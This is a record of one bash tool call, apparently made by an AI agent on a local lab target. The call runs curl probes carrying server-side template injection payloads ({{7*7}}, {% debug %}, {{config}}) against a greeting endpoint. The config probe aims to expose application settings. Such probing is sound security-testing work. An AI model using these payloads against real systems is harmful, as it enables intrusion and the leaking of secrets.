# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, URL编码花括号避免bash解析错误","directly_call_identifier":"ssti_probe_urlencoded","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"curl -s --noproxy '*' -H 'Host: localhost' 'http://127.0.0.1:32779/greet/?name=%7B%7B7*7%7D%7D' \u0026\u0026 echo '---' \u0026\u0026 curl -s --noproxy '*' -H 'Host: localhost' 'http://127.0.0.1:32779/greet/?name=%7B%25+debug+%25%7D' \u0026\u0026 echo '---' \u0026\u0026 curl -s --noproxy '*' -H 'Host: localhost' 'http://127.0.0.1:32779/greet/?name=%7B%7Bconfig%7D%7D'","shell":"bash","timeout":15}}
```

